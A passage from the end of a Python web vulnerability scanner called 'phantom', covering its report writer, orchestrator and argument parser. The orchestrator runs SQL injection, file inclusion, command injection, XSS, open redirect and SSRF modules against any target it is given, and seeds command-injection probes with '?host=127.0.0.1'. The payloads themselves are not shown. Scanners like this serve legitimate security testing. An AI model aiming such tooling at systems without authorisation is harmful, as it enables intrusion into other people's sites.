            if params:
                lines.append(f"- {url}: {', '.join(params)}")
        lines.append("")
        lines.append("## Forms")
        for f in self.crawler.forms:
            inputs = ", ".join(f"{i['name']}({i['type']})" for i in f["inputs"])
            lines.append(f"- {f['method'].upper()} {f['action']} — {inputs}")
        lines.append("")
        lines.append("## Findings")
        if not self.findings.items:
            lines.append("No findings.")
        for f in self.findings.by_severity():
            lines.append(f"### [{f['severity'].upper()}] {f['class']}")
            lines.append(f"**URL:** {f['url']}")
            lines.append(f"**Description:** {f['description']}")
            lines.append(f"**Evidence:**")
            lines.append("```")
            lines.append(f["evidence"])
            lines.append("```")
            lines.append("")
        return "\n".join(lines)

    def save(self, path):
        with open(path, "w") as f:
            f.write(self.markdown())
        log(f"[report] saved to {path}", "+")


# ─── ORCHESTRATOR ────────────────────────────────────────────────────────────
class Phantom:
    def __init__(self, target, args):
        self.target = target
        self.args = args
        self.base_url = get_base_url(target)
        self.findings = Findings()
        self.recon = None
        self.crawler = None
        self.dirb = []
        self.param_miner = None

    async def run(self):
        log(f"phantom v{__version__} — target: {self.base_url}", "I")
        async with HttpClient(self.base_url, timeout=self.args.timeout,
                              threads=self.args.threads,
                              proxy=self.args.proxy) as http:
            self.recon = Recon(http, self.findings)
            await self.recon.run()

            self.crawler = Crawler(http, self.findings, max_pages=self.args.max_pages)
            await self.crawler.run()

            if not self.args.skip_dirb:
                cd = ContentDiscovery(http, self.findings)
                self.dirb = await cd.run()

            self.param_miner = ParamMiner(http, self.findings)
            await self.param_miner.run(list(self.crawler.urls_with_params))

            all_urls = list(self.crawler.urls_with_params)
            # add discovered dirb paths as URLs to test
            for d in self.dirb:
                if "?" not in d["path"]:
                    all_urls.append(self.base_url + d["path"] + "?id=1")

            # ── VULN MODULES ──
            # Add candidate cmdi endpoints: every discovered path + /ping
            cmdi_urls = set(all_urls)
            for d in self.dirb:
                cmdi_urls.add(self.base_url + d["path"] + "?host=127.0.0.1")
            cmdi_urls.add(self.base_url + "/ping?host=127.0.0.1")
            await SQLiModule(http, self.findings).run(all_urls)
            await LFIModule(http, self.findings).run(all_urls)
            await CmdIModule(http, self.findings).run(list(cmdi_urls))
            await XSSModule(http, self.findings).run(all_urls)
            await OpenRedirectModule(http, self.findings).run(all_urls)
            if not self.args.skip_ssrf:
                await SSRFModule(http, self.findings).run(all_urls)

        report = Report(self.findings, self.recon, self.crawler, self.dirb, self.param_miner)
        out_path = self.args.output or f"phantom_report_{get_host(self.base_url)}_{int(time.time())}.md"
        report.save(out_path)
        log(f"done — {len(self.findings.items)} findings", "I")
        return report


def parse_args():
    ap = argparse.ArgumentParser(
        description="phantom — autonomous web vulnerability discovery + exploitation + reporting",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""examples:
  python3 phantom.py example.com
  python3 phantom.py http://staging.example.com --max-pages 100
  python3 phantom.py example.com --proxy http://127.0.0.1:8080 --threads 50
  python3 phantom.py example.com --skip-dirb --skip-ssrf
""")
    ap.add_argument("target", help="domain or URL")
    prep = ap.add_argument_group("performance")
    prep.add_argument("--threads", type=int, default=DEFAULT_THREADS)
    prep.add_argument("--timeout", type=int, default=DEFAULT_TIMEOUT)
    prep.add_argument("--proxy", default=None)
    prep.add_argument("--max-pages", type=int, default=50)
    prep.add_argument("--output", "-o", default=None)
    prep.add_argument("--skip-dirb", action="store_true")
    prep.add_argument("--skip-ssrf", action="store_true")
    return ap.parse_args()


async def main():
    args = parse_args()
    p = Phantom(target=args.target, args=args)
    await p.run()


if __name__ == "__main__":
    asyncio.run(main())
